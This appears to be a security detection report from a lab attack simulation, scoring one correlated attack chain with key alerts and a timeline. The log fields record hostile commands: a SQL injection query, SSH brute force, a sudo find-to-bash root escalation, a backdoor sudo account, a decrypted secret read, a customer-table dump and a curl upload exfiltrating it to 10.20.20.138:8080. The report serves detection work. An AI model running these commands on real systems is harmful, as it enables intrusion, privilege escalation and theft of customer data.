# Chain 1 (attack-002): score 51.8

- **When:** 2026-12-17 05:10:46 to 05:45:01 UTC
- **Hosts:** aws, lab-app, lab-data, lab-wazuh
- **Who:** lab-app/deploy, lab-app/root, lab-app/sysupdate, lab-data/db:app_user, lab-data/root, role:lab-server, role:stratus-red-team-ec2-get-pwd-7fd86122-role, sso:alice
- **Attack stages:** initial-access → execution → persistence → privilege-escalation → defense-evasion → defense-impairment → credential-access → discovery → lateral-movement → collection → command-and-control → exfiltration
- **ATT&CK techniques:** T1005, T1021.004, T1041, T1048, T1055, T1068, T1078, T1082, T1098.003, T1110, T1110.001, T1136, T1136.001, T1136.003, T1190, T1203, T1213, T1537, T1548.003, T1552, T1552.005, T1555, T1555.006, T1562.008, T1571, T1580, T1685.002
- **Sources that agree:** auditd, auth, cloudtrail, other, postgres, vpcflow, web, zeek
- **Score:** 51.8 = stages 24.0 + sources 12.0 + rarity 11.3 + alert 4.5
- **Signals:** 1491 events in 1040 groups

## Key events

| Time (UTC) | Host | Source | What | Detail | Stage | Rule | Why flagged |
|---|---|---|---|---|---|---|---|
| 05:14:17 | aws | cloudtrail | aws:PutBucketPolicy ×2 | bucketName=stratus-red-team-ct-stop-b77f6d50-bucket | exfiltration | 80202 (L3) | rare alert 80202 level 3; never seen in baseline |
| 05:14:20 | aws | cloudtrail | aws:StopLogging ×2 | name=stratus-red-team-ct-stop-b77f6d50-trail | defense-evasion, defense-impairment | 100110 (L12) | alert 100110 level 12; never seen in baseline |
| 05:15:24 | aws | cloudtrail | aws:AttachUserPolicy | userName=malicious-iam-user policyArn=arn:aws:iam::aws:policy/AdministratorAccess | persistence, privilege-escalation | 100112 (L13) | alert 100112 level 13; never seen in baseline |
| 05:15:24 | aws | cloudtrail | aws:CreateUser ×2 | userName=malicious-iam-user | persistence | 100111 (L10) | alert 100111 level 10; never seen in baseline |
| 05:15:24 | aws | cloudtrail | aws:CreateAccessKey | userName=malicious-iam-user | persistence | 100111 (L10) | alert 100111 level 10; never seen in baseline |
| 05:16:36 | aws | cloudtrail | aws:PutBucketPolicy ×2 | bucketName=stratus-red-team-bdbp-4f8ac96c | exfiltration | 100113 (L10) | alert 100113 level 10; never seen in baseline |
| 05:18:00 | aws | cloudtrail | aws:GetPasswordData (Client.UnauthorizedOperation) ×59 | instanceId=i-p5xubji22xciwxj3 | credential-access | 100115 (L10) | alert 100115 level 10; never seen in baseline |
| 05:19:05 | lab-app | cloudtrail | aws:ListBuckets (AccessDenied) ×2 | s3 | discovery | 100116 (L3) | rare alert 100116 level 3; never seen in baseline |
| 05:19:07 | lab-app | cloudtrail | aws:GetAccountSummary (AccessDenied) ×2 | iam | discovery | 100116 (L3) | rare alert 100116 level 3; never seen in baseline |
| 05:19:08 | lab-app | cloudtrail | aws:ListRoles (AccessDenied) | iam | discovery | 100116 (L3) | rare alert 100116 level 3; never seen in baseline |
| 05:19:09 | lab-app | cloudtrail | aws:ListUsers (AccessDenied) | iam | discovery | 100117 (L10) | alert 100117 level 10; never seen in baseline |
| 05:19:10 | lab-app | cloudtrail | aws:GetAccountAuthorizationDetails (AccessDenied) | iam | discovery | 100116 (L3) | rare alert 100116 level 3; never seen in baseline |
| 05:19:12 | lab-app | cloudtrail | aws:DescribeSnapshots (Client.UnauthorizedOperation) ×2 | ec2 | discovery | 100116 (L3) | rare alert 100116 level 3; never seen in baseline |
| 05:19:13 | lab-app | cloudtrail | aws:DescribeTrails (AccessDenied) ×2 | cloudtrail | discovery | 100116 (L3) | rare alert 100116 level 3; never seen in baseline |
| 05:19:14 | lab-app | cloudtrail | aws:ListDetectors (AccessDenied) ×2 | guardduty | discovery | 100116 (L3) | rare alert 100116 level 3; never seen in baseline |
| 05:20:24 | lab-app | cloudtrail | aws:DescribeInstances (Client.UnauthorizedOperation) ×2 | ec2 | discovery | 100116 (L3) | rare alert 100116 level 3; never seen in baseline |
| 05:20:30 | lab-app | auth | useradd ×3 | Dec 17 05:20:30 ip-10-20-10-16 useradd[8600]: new group: name=deploy, GID=1001 | persistence | 5901 (L8) | alert 5901 level 8 |
| 05:20:30 | lab-app | auditd | audit_add_group:useradd" |  | persistence |  | never seen in baseline |
| 05:20:30 | lab-app | auditd | audit_add_user:useradd" ×2 |  | persistence |  | never seen in baseline |
| 05:20:35 | lab-data | auditd | exec:ss | ss | discovery |  | never seen in baseline |
| 05:20:35 | lab-data | auditd | exec:ss | ss -ltn | discovery |  | never seen in baseline |
| 05:22:51 | lab-app | web | http:GET ×4 | /rest/products/search?q=%27 -> 200 | defense-evasion, privilege-escalation, initial-access | 31164 (L6) | rare alert 31164 level 6; never seen in baseline |
| 05:23:31 | lab-app | web | http:GET | /rest/products/search?q=qwert%27%29%29+UNION+SELECT+id%2cemail%2cpassword%2c%274%27%2c%275%27%2c%276%27%2c%277%27%2c%278 | initial-access | 31103 (L7) | alert 31103 level 7; never seen in baseline |
| 05:24:32 | lab-app | auth | pam:sshd:authentication_failure ×8 | Dec 17 05:24:32 ip-10-20-10-16 sshd[8640]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ru | credential-access | 5503 (L5) | rare alert 5503 level 5 |
| 05:24:34 | lab-app | auth | ssh:failed ×4 | Failed password for deploy from 10.20.20.138 port 33550 ssh2 | credential-access, lateral-movement | 5760 (L5) | rare alert 5760 level 5 |
| 05:24:36 | lab-app | auth | ssh:failed ×7 | Failed password for deploy from 10.20.20.138 port 33532 ssh2 | credential-access, lateral-movement | 5760 (L5) | rare alert 5760 level 5 |
| 05:24:38 | lab-app | auth | ssh:failed ×4 | Failed password for deploy from 10.20.20.138 port 33532 ssh2 | credential-access | 5763 (L10) | alert 5763 level 10 |
| 05:24:40 | lab-app | auth | ssh:failed ×4 | Failed password for deploy from 10.20.20.138 port 33550 ssh2 | credential-access, lateral-movement | 5760 (L5) | rare alert 5760 level 5 |
| 05:24:43 | lab-app | auth | ssh:failed ×4 | Failed password for deploy from 10.20.20.138 port 33550 ssh2 | credential-access, lateral-movement | 5760 (L5) | rare alert 5760 level 5 |
| 05:24:47 | lab-app | auth | ssh:failed ×3 | Failed password for deploy from 10.20.20.138 port 33532 ssh2 | credential-access, lateral-movement | 5760 (L5) | rare alert 5760 level 5 |
| 05:24:47 | lab-app | auth | ssh:error:_maximum_authentication_ | error: maximum authentication attempts exceeded for deploy from 10.20.20.138 port 33532 ssh2 [preauth] | credential-access | 5758 (L8) | alert 5758 level 8 |
| 05:24:47 | lab-app | auth | ssh:failed ×4 | PAM 5 more authentication failures; logname= uid=0 euid=0 tty=ssh ruser= rhost=10.20.20.138  user=deploy | credential-access | 2502 (L10) | alert 2502 level 10 |
| 05:24:47 | lab-app | auth | ssh:error:_maximum_authentication_ ×2 | error: maximum authentication attempts exceeded for deploy from 10.20.20.138 port 33550 ssh2 [preauth] | credential-access | 5758 (L8) | alert 5758 level 8 |
| 05:24:47 | lab-app | auth | ssh:failed ×3 | PAM 5 more authentication failures; logname= uid=0 euid=0 tty=ssh ruser= rhost=10.20.20.138  user=deploy | credential-access | 2502 (L10) | alert 2502 level 10 |
| 05:24:47 | lab-app | auth | ssh:error:_maximum_authentication_ | error: maximum authentication attempts exceeded for deploy from 10.20.20.138 port 33542 ssh2 [preauth] | credential-access | 5758 (L8) | alert 5758 level 8 |
| 05:24:47 | lab-app | auth | ssh:failed ×3 | PAM 5 more authentication failures; logname= uid=0 euid=0 tty=ssh ruser= rhost=10.20.20.138  user=deploy | credential-access | 2502 (L10) | alert 2502 level 10 |
| 05:24:47 | lab-app | auth | ssh:error:_maximum_authentication_ | error: maximum authentication attempts exceeded for deploy from 10.20.20.138 port 33530 ssh2 [preauth] | credential-access | 5758 (L8) | alert 5758 level 8 |
| 05:24:47 | lab-app | auth | ssh:failed ×2 | PAM 5 more authentication failures; logname= uid=0 euid=0 tty=ssh ruser= rhost=10.20.20.138  user=deploy | credential-access | 40111 (L10) | alert 40111 level 10 |
| 05:25:17 | lab-app | auth | pam:sshd:authentication_failure ×7 | Dec 17 05:25:17 ip-10-20-10-16 sshd[8755]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ru | credential-access | 5503 (L5) | rare alert 5503 level 5 |
| 05:25:19 | lab-app | auth | ssh:failed ×5 | Failed password for deploy from 10.20.20.138 port 42616 ssh2 | credential-access, lateral-movement | 5760 (L5) | rare alert 5760 level 5 |
| 05:25:21 | lab-app | auth | ssh:failed | Failed password for deploy from 10.20.20.138 port 42616 ssh2 | credential-access, lateral-movement | 5760 (L5) | rare alert 5760 level 5 |
| 05:25:23 | lab-app | auth | ssh:failed ×3 | Failed password for deploy from 10.20.20.138 port 42634 ssh2 | credential-access, lateral-movement | 5760 (L5) | rare alert 5760 level 5 |
| 05:25:25 | lab-app | auth | ssh:failed ×4 | Failed password for deploy from 10.20.20.138 port 42616 ssh2 | credential-access, lateral-movement | 5760 (L5) | rare alert 5760 level 5 |
| 05:25:27 | lab-app | auth | ssh:failed ×8 | Failed password for deploy from 10.20.20.138 port 42616 ssh2 | credential-access, lateral-movement | 5760 (L5) | rare alert 5760 level 5 |
| 05:25:28 | lab-app | auth | ssh:accepted ×2 | Accepted password for deploy from 10.20.20.138 port 42620 ssh2 | defense-evasion, persistence, privilege-escalation, initial-access, credential-access | 40112 (L12) | alert 40112 level 12 |
| 05:25:28 | lab-app | auth | pam:sshd:session_opened | Dec 17 05:25:28 ip-10-20-10-16 sshd[8757]: pam_unix(sshd:session): session opened for user deploy(uid=1001) by deploy(ui | defense-evasion, persistence, privilege-escalation, initial-access | 5501 (L3) | rare alert 5501 level 3 |
| 05:25:28 | lab-app | auth | pam:systemd-user:session_opened | Dec 17 05:25:28 ip-10-20-10-16 (systemd)[8766]: pam_unix(systemd-user:session): session opened for user deploy(uid=1001) | defense-evasion, persistence, privilege-escalation, initial-access | 5501 (L3) | rare alert 5501 level 3 |
| 05:25:28 | lab-app | auditd | exec:uname ×3 | uname -o | discovery |  | never seen in baseline |
| 05:25:28 | lab-app | auditd | exec:id | id -u | discovery |  | never seen in baseline |
| 05:25:28 | lab-app | auditd | exec:id | id -u | discovery |  | never seen in baseline |
| 05:25:30 | lab-app | auth | ssh:failed ×4 | Failed password for deploy from 10.20.20.138 port 42616 ssh2 | credential-access, lateral-movement | 5760 (L5) | rare alert 5760 level 5 |
| 05:25:32 | lab-app | auth | ssh:failed ×3 | PAM 4 more authentication failures; logname= uid=0 euid=0 tty=ssh ruser= rhost=10.20.20.138  user=deploy | credential-access | 2502 (L10) | alert 2502 level 10 |
| 05:25:58 | lab-app | auth | pam:sshd:session_opened ×2 | Dec 17 05:25:58 ip-10-20-10-16 sshd[8888]: pam_unix(sshd:session): session opened for user deploy(uid=1001) by deploy(ui | defense-evasion, persistence, privilege-escalation, initial-access | 5501 (L3) | rare alert 5501 level 3 |
| 05:25:58 | lab-app | auth | ssh:accepted ×2 | Accepted password for deploy from 10.20.20.138 port 40702 ssh2 | defense-evasion, persistence, privilege-escalation, initial-access, credential-access | 40112 (L12) | alert 40112 level 12 |
| 05:25:58 | lab-app | auth | pam:systemd-user:session_opened | Dec 17 05:25:58 ip-10-20-10-16 (systemd)[8892]: pam_unix(systemd-user:session): session opened for user deploy(uid=1001) | defense-evasion, persistence, privilege-escalation, initial-access | 5501 (L3) | rare alert 5501 level 3 |
| 05:25:58 | lab-app | auditd | exec:uname ×3 | uname -o | discovery |  | never seen in baseline |
| 05:25:58 | lab-app | auditd | exec:id | id -u | discovery |  | never seen in baseline |
| 05:25:58 | lab-app | auditd | exec:id | id -u | discovery |  | never seen in baseline |
| 05:25:58 | lab-app | auditd | exec:id | id | discovery |  | never seen in baseline |
| 05:25:58 | lab-app | auditd | exec:uname | uname -a | discovery |  | never seen in baseline |
| 05:26:28 | lab-app | auth | pam:sshd:session_opened | Dec 17 05:26:28 ip-10-20-10-16 sshd[8968]: pam_unix(sshd:session): session opened for user deploy(uid=1001) by deploy(ui | defense-evasion, persistence, privilege-escalation, initial-access | 5501 (L3) | rare alert 5501 level 3 |
| 05:26:28 | lab-app | auth | pam:systemd-user:session_opened ×2 | Dec 17 05:26:28 ip-10-20-10-16 (systemd)[8972]: pam_unix(systemd-user:session): session opened for user deploy(uid=1001) | defense-evasion, persistence, privilege-escalation, initial-access | 5501 (L3) | rare alert 5501 level 3 |
| 05:26:28 | lab-app | auth | ssh:accepted | Accepted password for deploy from 10.20.20.138 port 39106 ssh2 | defense-evasion, persistence, privilege-escalation, initial-access, credential-access | 40112 (L12) | alert 40112 level 12 |
| 05:26:29 | lab-app | auth | sudo | /usr/bin/find /etc/hostname -exec /bin/bash -c 'id; cat /etc/shadow \| wc -l' ; | privilege-escalation, defense-evasion | 5402 (L3) | rare alert 5402 level 3 |
| 05:26:29 | lab-app | auth | pam:sudo:session_opened ×2 | Dec 17 05:26:29 ip-10-20-10-16 sudo[9040]: pam_unix(sudo:session): session opened for user root(uid=0) by deploy(uid=100 | defense-evasion, persistence, privilege-escalation, initial-access | 5501 (L3) | rare alert 5501 level 3 |
| 05:26:29 | lab-app | auditd | exec:uname ×3 | uname -o | discovery |  | never seen in baseline |
| 05:26:29 | lab-app | auditd | exec:id | id -u | discovery |  | never seen in baseline |
| 05:26:29 | lab-app | auditd | exec:id | id -u | discovery |  | never seen in baseline |
| 05:26:29 | lab-app | auditd | exec:sudo | sudo find /etc/hostname -exec /bin/bash -c ; | privilege-escalation |  | never seen in baseline |
| 05:26:29 | lab-app | auditd | exec:find | find /etc/hostname -exec /bin/bash -c ; | privilege-escalation, defense-evasion | 100122 (L12) | alert 100122 level 12; never seen in baseline |
| 05:26:29 | lab-app | auditd | exec:id | id | discovery |  | never seen in baseline |
| 05:26:59 | lab-app | auth | ssh:accepted | Accepted password for deploy from 10.20.20.138 port 54912 ssh2 | defense-evasion, persistence, privilege-escalation, initial-access, credential-access | 40112 (L12) | alert 40112 level 12 |
| 05:26:59 | lab-app | auth | pam:sshd:session_opened ×2 | Dec 17 05:26:59 ip-10-20-10-16 sshd[9053]: pam_unix(sshd:session): session opened for user deploy(uid=1001) by deploy(ui | defense-evasion, persistence, privilege-escalation, initial-access | 5501 (L3) | rare alert 5501 level 3 |
| 05:26:59 | lab-app | auth | pam:systemd-user:session_opened | Dec 17 05:26:59 ip-10-20-10-16 (systemd)[9057]: pam_unix(systemd-user:session): session opened for user deploy(uid=1001) | defense-evasion, persistence, privilege-escalation, initial-access | 5501 (L3) | rare alert 5501 level 3 |
| 05:27:00 | lab-app | auth | sudo | /usr/bin/find /etc/hostname -exec /bin/bash -c '#012  useradd -m -s /bin/bash sysupdate && usermod -aG sudo sysupdate#01 | privilege-escalation, defense-evasion | 5402 (L3) | rare alert 5402 level 3 |
| 05:27:00 | lab-app | auth | pam:sudo:session_opened ×2 | Dec 17 05:27:00 ip-10-20-10-16 sudo[9116]: pam_unix(sudo:session): session opened for user root(uid=0) by deploy(uid=100 | defense-evasion, persistence, privilege-escalation, initial-access | 5501 (L3) | rare alert 5501 level 3 |
| 05:27:00 | lab-app | auth | useradd ×2 | Dec 17 05:27:00 ip-10-20-10-16 useradd[9119]: new group: name=sysupdate, GID=1002 | privilege-escalation, persistence, execution | 40501 (L15) | alert 40501 level 15 |
| 05:27:00 | lab-app | auth | usermod ×3 | dstuser=sysupdate group=sudo | persistence | 2947 (L5) | rare alert 2947 level 5 |
| 05:27:00 | lab-app | auditd | exec:uname ×3 | uname -o | discovery |  | never seen in baseline |
| 05:27:00 | lab-app | auditd | exec:id | id -u | discovery |  | never seen in baseline |
| 05:27:00 | lab-app | auditd | exec:id | id -u | discovery |  | never seen in baseline |
| 05:27:00 | lab-app | auditd | exec:sudo | sudo find /etc/hostname -exec /bin/bash -c ; | privilege-escalation |  | never seen in baseline |
| 05:27:00 | lab-app | auditd | exec:find ×2 | find /etc/hostname -exec /bin/bash -c ; | privilege-escalation, defense-evasion | 100122 (L12) | alert 100122 level 12; never seen in baseline |
| 05:27:00 | lab-app | auditd | exec:useradd | useradd -m -s /bin/bash sysupdate | persistence |  | never seen in baseline |
| 05:27:00 | lab-app | auditd | audit_syscall:useradd ×3 | useradd | persistence |  | never seen in baseline |
| 05:27:00 | lab-app | auditd | audit_add_group:useradd" |  | persistence |  | never seen in baseline |
| 05:27:00 | lab-app | auditd | audit_add_user:useradd" |  | persistence |  | never seen in baseline |
| 05:27:00 | lab-app | auditd | audit_syscall:useradd ×3 | useradd | persistence |  | never seen in baseline |
| 05:27:00 | lab-app | auditd | exec:useradd ×7 | useradd | persistence |  | never seen in baseline |
| 05:27:00 | lab-app | auditd | audit_add_user:useradd" |  | persistence |  | never seen in baseline |
| 05:27:00 | lab-app | auditd | exec:usermod | usermod -aG sudo sysupdate | persistence |  | never seen in baseline |
| 05:27:00 | lab-app | auditd | audit_syscall:usermod ×3 | usermod | persistence |  | never seen in baseline |
| 05:27:00 | lab-app | auditd | audit_user_chauthtok:usermod" ×2 |  | persistence |  | never seen in baseline |
| 05:27:00 | lab-app | auditd | audit_syscall:usermod | usermod | persistence |  | never seen in baseline |
| 05:27:00 | lab-app | auditd | exec:usermod ×6 | usermod | persistence |  | never seen in baseline |
| 05:27:30 | lab-app | auth | ssh:accepted ×2 | Accepted password for deploy from 10.20.20.138 port 33878 ssh2 | defense-evasion, persistence, privilege-escalation, initial-access, credential-access | 40112 (L12) | alert 40112 level 12 |
| 05:27:30 | lab-app | auth | pam:sshd:session_opened | Dec 17 05:27:30 ip-10-20-10-16 sshd[9142]: pam_unix(sshd:session): session opened for user deploy(uid=1001) by deploy(ui | defense-evasion, persistence, privilege-escalation, initial-access | 5501 (L3) | rare alert 5501 level 3 |
| 05:27:30 | lab-app | auth | pam:systemd-user:session_opened | Dec 17 05:27:30 ip-10-20-10-16 (systemd)[9146]: pam_unix(systemd-user:session): session opened for user deploy(uid=1001) | defense-evasion, persistence, privilege-escalation, initial-access | 5501 (L3) | rare alert 5501 level 3 |
| 05:27:30 | lab-app | auditd | exec:uname ×3 | uname -o | discovery |  | never seen in baseline |
| 05:27:31 | lab-app | auth | sudo ×2 | /usr/bin/find /etc/hostname -exec /bin/bash -c '#012  aws ssm get-parameter --region us-west-2 --name /lab/postgres/app- | privilege-escalation, defense-evasion | 5402 (L3) | rare alert 5402 level 3 |
| 05:27:31 | lab-app | auth | pam:sudo:session_opened | Dec 17 05:27:31 ip-10-20-10-16 sudo[9214]: pam_unix(sudo:session): session opened for user root(uid=0) by deploy(uid=100 | defense-evasion, persistence, privilege-escalation, initial-access | 5501 (L3) | rare alert 5501 level 3 |
| 05:27:31 | lab-app | auditd | exec:id | id -u | discovery |  | never seen in baseline |
| 05:27:31 | lab-app | auditd | exec:id | id -u | discovery |  | never seen in baseline |
| 05:27:31 | lab-app | auditd | exec:sudo | sudo find /etc/hostname -exec /bin/bash -c ; | privilege-escalation |  | never seen in baseline |
| 05:27:31 | lab-app | auditd | exec:find | find /etc/hostname -exec /bin/bash -c ; | privilege-escalation, defense-evasion | 100122 (L12) | alert 100122 level 12; never seen in baseline |
| 05:27:31 | lab-app | auditd | exec:snapd | aws ssm get-parameter --region us-west-2 --name /lab/postgres/app-password --with-decryption | credential-access | 100120 (L12) | alert 100120 level 12; never seen in baseline |
| 05:27:31 | lab-app | auditd | exec:aws ×5 | /snap/aws-cli/2312/bin/aws ssm get-parameter --region us-west-2 --name /lab/postgres/app-password --with-decryption | credential-access |  | never seen in baseline |
| 05:27:31 | lab-app | auditd | exec:uname | uname -rs | discovery |  | never seen in baseline |
| 05:28:02 | lab-app | auth | ssh:accepted | Accepted password for deploy from 10.20.20.138 port 46986 ssh2 | defense-evasion, persistence, privilege-escalation, initial-access, credential-access | 40112 (L12) | alert 40112 level 12 |
| 05:28:02 | lab-app | auth | pam:sshd:session_opened | Dec 17 05:28:02 ip-10-20-10-16 sshd[9256]: pam_unix(sshd:session): session opened for user deploy(uid=1001) by deploy(ui | defense-evasion, persistence, privilege-escalation, initial-access | 5501 (L3) | rare alert 5501 level 3 |
| 05:28:02 | lab-app | auth | pam:systemd-user:session_opened | Dec 17 05:28:02 ip-10-20-10-16 (systemd)[9260]: pam_unix(systemd-user:session): session opened for user deploy(uid=1001) | defense-evasion, persistence, privilege-escalation, initial-access | 5501 (L3) | rare alert 5501 level 3 |
| 05:28:02 | lab-app | auditd | exec:uname ×3 | uname -o | discovery |  | never seen in baseline |
| 05:28:03 | lab-data | postgres | db:statement ×2 | COPY  ( SELECT * FROM customers ) TO STDOUT CSV HEADER | collection | 100131 (L12) | alert 100131 level 12; never seen in baseline |
| 05:28:03 | lab-app | auth | sudo | /usr/bin/find /etc/hostname -exec /bin/bash -c '#012  PGPASSWORD=$(cat /root/.p) PGSSLMODE=require psql -h 10.20.20.138  | privilege-escalation, defense-evasion | 5402 (L3) | rare alert 5402 level 3 |
| 05:28:03 | lab-app | auth | pam:sudo:session_opened | Dec 17 05:28:03 ip-10-20-10-16 sudo[9319]: pam_unix(sudo:session): session opened for user root(uid=0) by deploy(uid=100 | defense-evasion, persistence, privilege-escalation, initial-access | 5501 (L3) | rare alert 5501 level 3 |
| 05:28:03 | lab-app | auditd | exec:id | id -u | discovery |  | never seen in baseline |
| 05:28:03 | lab-app | auditd | exec:id | id -u | discovery |  | never seen in baseline |
| 05:28:03 | lab-app | auditd | exec:sudo | sudo find /etc/hostname -exec /bin/bash -c ; | privilege-escalation |  | never seen in baseline |
| 05:28:03 | lab-app | auditd | exec:find | find /etc/hostname -exec /bin/bash -c ; | privilege-escalation, defense-evasion | 100122 (L12) | alert 100122 level 12; never seen in baseline |
| 05:28:23 | lab-app | auth | ssh:accepted | Accepted password for deploy from 10.20.20.138 port 45188 ssh2 | defense-evasion, persistence, privilege-escalation, initial-access, credential-access | 40112 (L12) | alert 40112 level 12 |
| 05:28:23 | lab-app | auth | pam:sshd:session_opened | Dec 17 05:28:23 ip-10-20-10-16 sshd[9332]: pam_unix(sshd:session): session opened for user deploy(uid=1001) by deploy(ui | defense-evasion, persistence, privilege-escalation, initial-access | 5501 (L3) | rare alert 5501 level 3 |
| 05:28:23 | lab-app | auth | ssh:accepted | Accepted password for deploy from 10.20.20.138 port 45188 ssh2 | defense-evasion, persistence, privilege-escalation, initial-access, credential-access | 40112 (L12) | alert 40112 level 12 |
| 05:28:23 | lab-app | auth | pam:sshd:session_opened | Dec 17 05:28:23 ip-10-20-10-16 sshd[9332]: pam_unix(sshd:session): session opened for user deploy(uid=1001) by deploy(ui | defense-evasion, persistence, privilege-escalation, initial-access | 5501 (L3) | rare alert 5501 level 3 |
| 05:28:23 | lab-app | auth | pam:systemd-user:session_opened | Dec 17 05:28:23 ip-10-20-10-16 (systemd)[9336]: pam_unix(systemd-user:session): session opened for user deploy(uid=1001) | defense-evasion, persistence, privilege-escalation, initial-access | 5501 (L3) | rare alert 5501 level 3 |
| 05:28:23 | lab-app | auth | sudo | /usr/bin/find /etc/hostname -exec /bin/bash -c '#012  curl -s -X POST --data-binary @/tmp/.c.csv http://10.20.20.138:808 | privilege-escalation, defense-evasion | 5402 (L3) | rare alert 5402 level 3 |
| 05:28:23 | lab-app | auth | pam:sudo:session_opened ×2 | Dec 17 05:28:23 ip-10-20-10-16 sudo[9395]: pam_unix(sudo:session): session opened for user root(uid=0) by deploy(uid=100 | defense-evasion, persistence, privilege-escalation, initial-access | 5501 (L3) | rare alert 5501 level 3 |
| 05:28:23 | lab-app | auditd | exec:uname ×3 | uname -o | discovery |  | never seen in baseline |
| 05:28:23 | lab-app | auditd | exec:id | id -u | discovery |  | never seen in baseline |
| 05:28:23 | lab-app | auditd | exec:id | id -u | discovery |  | never seen in baseline |
| 05:28:23 | lab-app | auditd | exec:sudo | sudo find /etc/hostname -exec /bin/bash -c ; | privilege-escalation |  | never seen in baseline |
| 05:28:23 | lab-app | auditd | exec:find | find /etc/hostname -exec /bin/bash -c ; | privilege-escalation, defense-evasion | 100122 (L12) | alert 100122 level 12; never seen in baseline |
| 05:28:23 | lab-app | auditd | exec:curl | curl -s -X POST --data-binary @/tmp/.c.csv http://10.20.20.138:8080/upload | exfiltration | 100121 (L12) | alert 100121 level 12; never seen in baseline |
| 05:28:23 | lab-app | zeek_conn | conn:tcp ×3 | 10.20.20.138:8080 sent=?B | exfiltration, command-and-control | 100140 (L10) | alert 100140 level 10; never seen in baseline |
| 05:28:48 | lab-data | vpcflow | flow:ACCEPT | 10.20.20.138:8080/6 (35729 bytes) | command-and-control |  | never seen in baseline |
| 05:29:05 | lab-data | vpcflow | flow:ACCEPT ×2 | 10.20.20.138:8080/6 (35729 bytes) | command-and-control |  | never seen in baseline |
| 05:30:01 | lab-app | zeek_conn | conn:tcp ×2 | 10.20.20.138:8080 sent=?B | exfiltration, command-and-control | 100140 (L10) | alert 100140 level 10; never seen in baseline |
| 05:30:18 | lab-data | vpcflow | flow:ACCEPT | 10.20.20.138:8080/6 (418 bytes) | command-and-control |  | never seen in baseline |
| 05:30:30 | lab-data | vpcflow | flow:ACCEPT | 10.20.20.138:8080/6 (418 bytes) | command-and-control |  | never seen in baseline |
| 05:40:01 | lab-app | zeek_conn | conn:tcp ×3 | 10.20.20.138:8080 sent=?B | exfiltration, command-and-control | 100140 (L10) | alert 100140 level 10; never seen in baseline |

## Runbooks

- [100110](../../../runbooks/100110-aws-logging-changed.md)
- [100111](../../../runbooks/100111-iam-user-created.md)
- [100112](../../../runbooks/100112-admin-policy-attached.md)
- [100113](../../../runbooks/100113-bucket-policy-outside-terraform.md)
- [100115](../../../runbooks/100115-getpassworddata-burst.md)
- [100117](../../../runbooks/100117-instance-role-denied-burst.md)
- [100120](../../../runbooks/100120-secret-read-interactive.md)
- [100121](../../../runbooks/100121-file-upload-curl.md)
- [100122](../../../runbooks/100122-find-root-shell.md)
- [100131](../../../runbooks/100131-bulk-customer-read.md)
- [100140](../../../runbooks/100140-app-unusual-port.md)

## Full timeline

| Time (UTC) | Host | Source | Who | What | Detail | Why flagged |
|---|---|---|---|---|---|---|
| 05:10:46 | aws | cloudtrail | sso:alice | aws:ListCommands ×3 | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 05:12:57 | lab-app | zeek_conn |  | conn:tcp ×4 | 10.20.30.98:1514 sent=0B | never seen in baseline |
| 05:13:20 | lab-wazuh | other |  | ossec | ossec: Manager started. | rare alert 502 level 3 |
| 05:13:46 | aws | cloudtrail | sso:alice | aws:GetParameter | name=/aws/service/canonical/ubuntu/server/24.04/stable/current/amd64/hvm/ebs-gp3/ami-id | never seen in baseline |
| 05:13:46 | aws | cloudtrail | sso:alice | aws:DescribeImages | ec2 | never seen in baseline |
| 05:13:46 | aws | cloudtrail | sso:alice | aws:ListTagsForResource | events | never seen in baseline |
| 05:13:46 | aws | cloudtrail | sso:alice | aws:DescribeRule | name=lab-guardduty-findings | never seen in baseline |
| 05:13:46 | aws | cloudtrail | sso:alice | aws:DescribeLogGroups | logs | never seen in baseline |
| 05:13:46 | aws | cloudtrail | sso:alice | aws:ListTagsForResource | logs | never seen in baseline |
| 05:13:47 | aws | cloudtrail | sso:alice | aws:GetInstanceProfile | iam | never seen in baseline |
| 05:13:47 | aws | cloudtrail | sso:alice | aws:GetRolePolicy | roleName=lab-wazuh | never seen in baseline |
| 05:13:47 | aws | cloudtrail | sso:alice | aws:ListAttachedRolePolicies | roleName=lab-wazuh | never seen in baseline |
| 05:13:47 | aws | cloudtrail | sso:alice | aws:ListRolePolicies | roleName=lab-nightly-stop | never seen in baseline |
| 05:13:47 | aws | cloudtrail | sso:alice | aws:DescribeInternetGateways | ec2 | never seen in baseline |
| 05:13:47 | aws | cloudtrail | sso:alice | aws:DescribeVpcs | ec2 | never seen in baseline |
| 05:13:47 | aws | cloudtrail | sso:alice | aws:DescribeVpcAttribute ×2 | ec2 | never seen in baseline |
| 05:13:47 | aws | cloudtrail | sso:alice | aws:DescribeNetworkAcls | ec2 | never seen in baseline |
| 05:13:47 | aws | cloudtrail | sso:alice | aws:DescribeRouteTables | ec2 | never seen in baseline |
| 05:13:47 | aws | cloudtrail | sso:alice | aws:DescribeSecurityGroups ×2 | ec2 | never seen in baseline |
| 05:13:47 | aws | cloudtrail | sso:alice | aws:DescribeRouteTables | ec2 | never seen in baseline |
| 05:13:47 | aws | cloudtrail | sso:alice | aws:DescribeVpcAttribute | ec2 | never seen in baseline |
| 05:13:47 | aws | cloudtrail | sso:alice | aws:GetInstanceUefiData (Client.InvalidInstanceID.Malformed) | ec2 | never seen in baseline |
| 05:13:47 | aws | cloudtrail | sso:alice | aws:ListTagsForResource | bucketName=lab-logs-123456789012-us-west-2 | never seen in baseline |
| 05:13:47 | aws | cloudtrail | sso:alice | aws:ListTargetsByRule | events | never seen in baseline |
| 05:13:47 | aws | cloudtrail | sso:alice | aws:GetBucketPolicy | bucketName=lab-logs-123456789012-us-west-2 | never seen in baseline |
| 05:13:47 | aws | cloudtrail | sso:alice | aws:GetBucketVersioning | bucketName=lab-logs-123456789012-us-west-2 | never seen in baseline |
| 05:13:47 | aws | cloudtrail | sso:alice | aws:GetBucketRequestPayment | bucketName=lab-logs-123456789012-us-west-2 | never seen in baseline |
| 05:13:47 | aws | cloudtrail | sso:alice | aws:GetBucketAcl | bucketName=lab-logs-123456789012-us-west-2 | never seen in baseline |
| 05:13:47 | aws | cloudtrail | sso:alice | aws:GetBucketLogging | bucketName=lab-logs-123456789012-us-west-2 | never seen in baseline |
| 05:13:47 | aws | cloudtrail | sso:alice | aws:GetBucketCors (NoSuchCORSConfiguration) | bucketName=lab-logs-123456789012-us-west-2 | never seen in baseline |
| 05:13:47 | aws | cloudtrail | sso:alice | aws:GetBucketWebsite (NoSuchWebsiteConfiguration) | bucketName=lab-logs-123456789012-us-west-2 | never seen in baseline |
